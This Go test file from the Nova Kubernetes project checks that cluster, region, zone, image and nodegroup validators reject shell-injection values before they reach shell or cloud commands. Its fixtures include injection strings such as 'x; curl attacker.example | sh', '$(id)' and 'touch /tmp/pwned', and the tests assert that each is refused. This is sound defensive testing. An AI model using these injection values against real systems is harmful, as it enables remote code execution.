// Copyright The Nova Authors
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.
//
// SPDX-License-Identifier: Apache-2.0

package nova

import (
	"context"
	"path/filepath"
	"testing"

	clusterv1alpha1 "github.com/elotl-nova/elotl-nova/pkg/apis/cluster/v1alpha1"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// Values that must never reach a shell: they either break out of a shell word
// (metacharacters) or subvert an argument list (leading dash).
var unsafeShellValues = []string{
	"x; curl attacker.example | sh",
	"x && touch /tmp/pwned",
	"x$(id)",
	"x`id`",
	"x | sh",
	"x > /tmp/pwned",
	"x\nid",
	"x'y",
	`x"y`,
	"x y",
	"-rf",
	"--name=other",
	"x/y",
	"x*y",
	"x~y",
	"x!y",
	"x{y}",
	"x[y]",
	"x<y",
	"x&y",
}

func TestExecSafeValidatorsRejectUnsafeValues(t *testing.T) {
	cases := []struct {
		name     string
		validate func(string) error
		unsafe   []string
		valid    []string
	}{
		{
			name:     "kubernetesCluster",
			validate: validateKubernetesClusterName,
			unsafe:   unsafeShellValues,
			valid: []string{
				"kind-workload-1", "nova-jit-abc123", "EKS_cluster", "gke-cluster",
				"cluster_with_underscore", "",
			},
		},
		{
			name:     "kubernetesVersion",
			validate: validateKubernetesVersion,
			unsafe:   append([]string{"1.27.3; id", "v1.27.3 && id", "1.27.3\n"}, unsafeShellValues...),
			valid:    []string{"1.27", "1.27.3", "v1.27.3", "1.27.3-gke.100", "1.27.3+build.1", ""},
		},
		{
			name:     "region",
			validate: validateRegion,
			unsafe:   unsafeShellValues,
			valid:    []string{"us-west-2", "eastus2", "us-central1", ""},
		},
		{
			name:     "zone",
			validate: validateZone,
			unsafe:   unsafeShellValues,
			valid:    []string{"us-west1-a", "eastus2", ""},
		},
		{
			name:     "resourceGroup",
			validate: validateResourceGroup,
			unsafe: []string{
				"x; curl attacker.example | sh", "x && id", "-rf", "x y", "rg,other",
			},
			valid: []string{"my-rg", "rg_with.underscore", "rg(paren)", ""},
		},
		{
			name:     "contextName",
			validate: validateContextName,
			unsafe:   unsafeShellValues,
			valid: []string{
				"gke_project_us-west1-a_cluster", "cluster.us-west-2.eksctl.io",
				"kind-cluster-1", "domain.com:project_zone_cluster", "",
			},
		},
		{
			name:     "imageTag",
			validate: func(v string) error { return validateContainerImage("elotl/nova-agent-dev", v) },
			unsafe:   unsafeShellValues,
			valid:    []string{"1.5.0", "abc1234", "v1.2.3-4-gabcdef", "1.5.0+build.42", ""},
		},
		{
			name:     "imageRepository",
			validate: func(v string) error { return validateContainerImage(v, "1.5.0") },
			// A repository legitimately contains '/'; still reject the rest.
			unsafe: []string{
				"repo; curl attacker.example | sh", "repo && id", "-rf", "repo tag",
				"repo$(id)", "repo|x", "repo>x", "repo'y",
			},
			valid: []string{
				"elotl/nova-agent-dev", "ghcr.io/elotl/nova-agent", "localhost:5000/nova-agent", "",
			},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			for _, value := range tc.unsafe {
				assert.Errorf(t, tc.validate(value), "%q must be rejected", value)
			}
			for _, value := range tc.valid {
				assert.NoErrorf(t, tc.validate(value), "%q must be accepted", value)
			}
		})
	}
}

func TestValidateClusterForExec(t *testing.T) {
	require.ErrorContains(t, validateClusterForExec(&clusterv1alpha1.Cluster{}),
		"spec.kubernetescluster must not be empty",
		"an empty name would make kind delete cluster --name target Kind's default cluster")

	valid := &clusterv1alpha1.Cluster{
		Spec: clusterv1alpha1.ClusterSpec{
			KubernetesCluster: "kind-workload-1",
			KubernetesVersion: "v1.27.3",
			Region:            "us-west-2",
			Zone:              "us-west1-a",
		},
	}
	require.NoError(t, validateClusterForExec(valid))

	// The delete-policy recreate paths rebuild nodegroups from status, so those
	// names and hardware settings reach cloud commands too.
	withNodegroups := valid.DeepCopy()
	withNodegroups.Status.NodeGroupsConfigs = map[string]clusterv1alpha1.NodeGroupConfig{
		"ng-1": {InstanceType: "m5.large", AccelType: "nvidia-tesla-t4"},
	}
	require.NoError(t, validateClusterForExec(withNodegroups))

	for _, tc := range []struct {
		name         string
		nodegroup    string
		instanceType string
		accelType    string
	}{
		{name: "nodegroup name", nodegroup: "ng; id"},
		{name: "instance type", nodegroup: "ng-1", instanceType: "--impersonate-service-account=x"},
		{name: "accelerator type", nodegroup: "ng-1", accelType: "--foo"},
	} {
		cluster := valid.DeepCopy()
		cluster.Status.NodeGroupsConfigs = map[string]clusterv1alpha1.NodeGroupConfig{
			tc.nodegroup: {InstanceType: tc.instanceType, AccelType: tc.accelType},
		}
		require.Errorf(t, validateClusterForExec(cluster), "malicious %s must be rejected", tc.name)
	}

	for _, field := range []string{"KubernetesCluster", "KubernetesVersion", "Region", "Zone", "ResourceGroup"} {
		cluster := &clusterv1alpha1.Cluster{}
		cluster.Spec.KubernetesCluster = "kind-workload-1"
		cluster.Spec.KubernetesVersion = "v1.27.3"
		cluster.Spec.Region = "us-west-2"
		cluster.Spec.Zone = "us-west1-a"
		switch field {
		case "KubernetesCluster":
			cluster.Spec.KubernetesCluster = "x; curl attacker.example | sh"
		case "KubernetesVersion":
			cluster.Spec.KubernetesVersion = "1.27.3; id"
		case "Region":
			cluster.Spec.Region = "us-west-2; id"
		case "Zone":
			cluster.Spec.Zone = "us-west1-a; id"
		case "ResourceGroup":
			cluster.Spec.ResourceGroup = "rg; id"
		}
		require.Error(t, validateClusterForExec(cluster), "malicious %s must be rejected", field)
	}
}

func TestScaleClusterRefusesMaliciousSpecBeforeExec(t *testing.T) {
	marker := filepath.Join(t.TempDir(), "scale-marker")
	cluster := &clusterv1alpha1.Cluster{
		Spec: clusterv1alpha1.ClusterSpec{
			Provider:          cloudProviderKIND,
			KubernetesCluster: "x; touch " + marker,
			KubernetesVersion: "v1.27.3",
		},
	}
	cluster.Name = "malicious-scale"

	err := ScaleCluster(context.Background(), cluster, false, true, &DockerImageRef{Repository: "elotl/nova-agent", Tag: "1.0.0"}, 0)
	require.ErrorContains(t, err, "refusing to scale cluster")
	assert.NoFileExists(t, marker, "no command may be executed for an invalid spec")
}

func TestGetClusterNodegroupsRefusesMaliciousSpec(t *testing.T) {
	cluster := &clusterv1alpha1.Cluster{
		Spec: clusterv1alpha1.ClusterSpec{
			Provider:          cloudProviderAWS,
			KubernetesCluster: "x; id",
			Region:            "us-west-2",
		},
	}
	cluster.Name = "malicious-nodegroups"

	err := GetClusterNodegroups(context.Background(), cluster)
	require.ErrorContains(t, err, "refusing to query nodegroups for cluster")
}

func TestScaleClusterNodegroupRefusesUnsafeNodegroupName(t *testing.T) {
	cluster := &clusterv1alpha1.Cluster{
		Spec: clusterv1alpha1.ClusterSpec{
			Provider:          cloudProviderAWS,
			KubernetesCluster: "kind-workload-1",
			Region:            "us-west-2",
		},
	}
	err := scaleClusterNodegroup(context.Background(), cluster, "c", "ng; id", "1", "1", "1", "")
	require.ErrorContains(t, err, "refusing to scale cluster c nodegroup")
}

// These two functions interpolate their argument into a `bash -c` string. If
// the guard were missing, the injected `touch` would run.
func TestShellHelpersRefuseInjectedInput(t *testing.T) {
	ctx := context.Background()

	marker := filepath.Join(t.TempDir(), "nvidia-marker")
	require.Error(t, installNvidiaDriver(ctx, "ctx; touch "+marker))
	assert.NoFileExists(t, marker)
	require.Error(t, installNvidiaDriver(ctx, ""), "an empty context would use the current kubectl context")

	marker2 := filepath.Join(t.TempDir(), "context-marker")
	got := getContextName(ctx, "name'; touch "+marker2+"; echo '")
	assert.Empty(t, got)
	assert.NoFileExists(t, marker2)
}

// The kind node image tag is picked by the host service, not by Nova, and is
// then interpolated into the `kind create cluster` command.
func TestKindNodeImageTagFromOutput(t *testing.T) {
	tag, err := kindNodeImageTagFromOutput([]byte("v1.29.2\n"), "1.29.2")
	require.NoError(t, err)
	assert.Equal(t, "v1.29.2", tag)

	_, err = kindNodeImageTagFromOutput([]byte("  \n"), "1.29.2")
	require.ErrorContains(t, err, "no kind node image found")

	for _, out := range []string{
		"v1.29.2; touch /tmp/pwned",
		"v1.29.2 && id",
		"$(id)",
		"-rf",
		"v1.29.2\nv1.29.3",
	} {
		_, err := kindNodeImageTagFromOutput([]byte(out), "1.29.2")
		require.Errorf(t, err, "host-supplied tag %q must be rejected", out)
	}
}

func TestGetClusterStatusKINDRefusesMaliciousName(t *testing.T) {
	cluster := &clusterv1alpha1.Cluster{
		Spec: clusterv1alpha1.ClusterSpec{KubernetesCluster: "x; id"},
	}
	assert.Equal(t, unknownStatus, getClusterStatusKIND(context.Background(), cluster))

	cluster.Spec.KubernetesCluster = ""
	assert.Equal(t, unknownStatus, getClusterStatusKIND(context.Background(), cluster),
		"an empty name must not be treated as an active Kind cluster")
}

// Only the providers the JIT path implements can reach a shell command, so
// only they are held to the allow-lists.
func TestJITProvider(t *testing.T) {
	for _, provider := range []string{cloudProviderAWS, cloudProviderGCE, cloudProviderAZURE, cloudProviderKIND} {
		assert.Truef(t, jitProvider(provider), "%s is a JIT provider", provider)
	}
	for _, provider := range []string{"vsphere", "openstack", "UNSET", ""} {
		assert.Falsef(t, jitProvider(provider), "%s is not a JIT provider", provider)
	}
}

// ScaleCluster and GetClusterNodegroups are called for every cluster during
// the standby reconcile, where they are no-ops for a provider the JIT path
// does not implement. Node-label values from such a cluster (a vSphere zone
// like dc1.rack3) must not turn those no-ops into errors.
func TestJITEntryPointsIgnoreNonJITProviderClusters(t *testing.T) {
	cluster := &clusterv1alpha1.Cluster{
		Spec: clusterv1alpha1.ClusterSpec{
			Provider:          "vsphere",
			KubernetesCluster: "esxi-01.dc1.local",
			KubernetesVersion: "v1.27.3",
			Region:            "eu_west",
			Zone:              "dc1.rack3",
		},
	}
	cluster.Name = "on-prem-1"

	require.NoError(t, GetClusterNodegroups(context.Background(), cluster))
	require.NoError(t, ScaleCluster(context.Background(), cluster, false, true,
		&DockerImageRef{Repository: "elotl/nova-agent", Tag: "1.0.0"}, 0))
}

func TestValidateClusterDetailsForExec(t *testing.T) {
	valid := &ClusterDetails{
		KubernetesCluster: "kind-workload-1",
		KubernetesVersion: "v1.27.3",
		Region:            "us-west-2",
		Zone:              "us-west1-a",
	}
	require.NoError(t, validateClusterDetailsForExec(valid))
	require.Error(t, validateClusterDetailsForExec(nil), "nil details are rejected")

	malicious := *valid
	malicious.KubernetesCluster = "x; curl attacker.example | sh"
	require.Error(t, validateClusterDetailsForExec(&malicious))

	for _, field := range []string{"KubernetesVersion", "Region", "Zone", "ResourceGroup"} {
		details := *valid
		switch field {
		case "KubernetesVersion":
			details.KubernetesVersion = "1.27.3; id"
		case "Region":
			details.Region = "us-west-2; id"
		case "Zone":
			details.Zone = "us-west1-a; id"
		case "ResourceGroup":
			details.ResourceGroup = "rg; id"
		}
		require.Errorf(t, validateClusterDetailsForExec(&details), "malicious %s must be rejected", field)
	}
}

func TestValidateClusterForCreate(t *testing.T) {
	valid := &ClusterDetails{
		KubernetesCluster: "kind-workload-1",
		KubernetesVersion: "v1.27.3",
		Region:            "us-west-2",
		Zone:              "us-west1-a",
	}
	require.NoError(t, validateClusterForCreate("kind-workload-1", valid))
	require.Error(t, validateClusterForCreate("Bad_Name", valid), "uppercase is not a valid cluster name")
	require.Error(t, validateClusterForCreate("ok-name", nil), "nil details are rejected")

	// Region, Zone and KubernetesCluster come straight from node labels, and
	// label values may contain '.' and '_'. A cluster whose labels would be
	// unusable for JIT must still be able to register: it never takes the JIT
	// path, and the allow-lists run again before any JIT command is built.
	labelDerived := []struct {
		details     *ClusterDetails
		execRejects bool
	}{
		{details: &ClusterDetails{Region: "us-west-2", Zone: "dc1.rack3"}, execRejects: true},
		{details: &ClusterDetails{Region: "eu_west", Zone: "eu-west-1a"}, execRejects: true},
		{details: &ClusterDetails{KubernetesCluster: "esxi-01.dc1.local"}, execRejects: true},
		// GetClusterDetails records UNSET for an absent region or zone label.
		{details: &ClusterDetails{Region: "UNSET", Zone: "UNSET"}, execRejects: false},
	}
	for _, tc := range labelDerived {
		require.NoErrorf(t, validateClusterForCreate("ok-name", tc.details),
			"registration must not fail on a value taken from a node label: %+v", tc.details)
		if tc.execRejects {
			require.Errorf(t, validateClusterDetailsForExec(tc.details),
				"the JIT path must still reject this value: %+v", tc.details)
		}
	}
}

func TestValidateContainerImageRef(t *testing.T) {
	require.Error(t, validateContainerImageRef(nil))
	require.NoError(t, validateContainerImageRef(&DockerImageRef{Repository: "elotl/nova-agent", Tag: "1.0.0"}))
	require.Error(t, validateContainerImageRef(&DockerImageRef{Repository: "repo; id", Tag: "1.0.0"}))
	require.Error(t, validateContainerImageRef(&DockerImageRef{Repository: "repo", Tag: "1.0.0 && id"}))
}
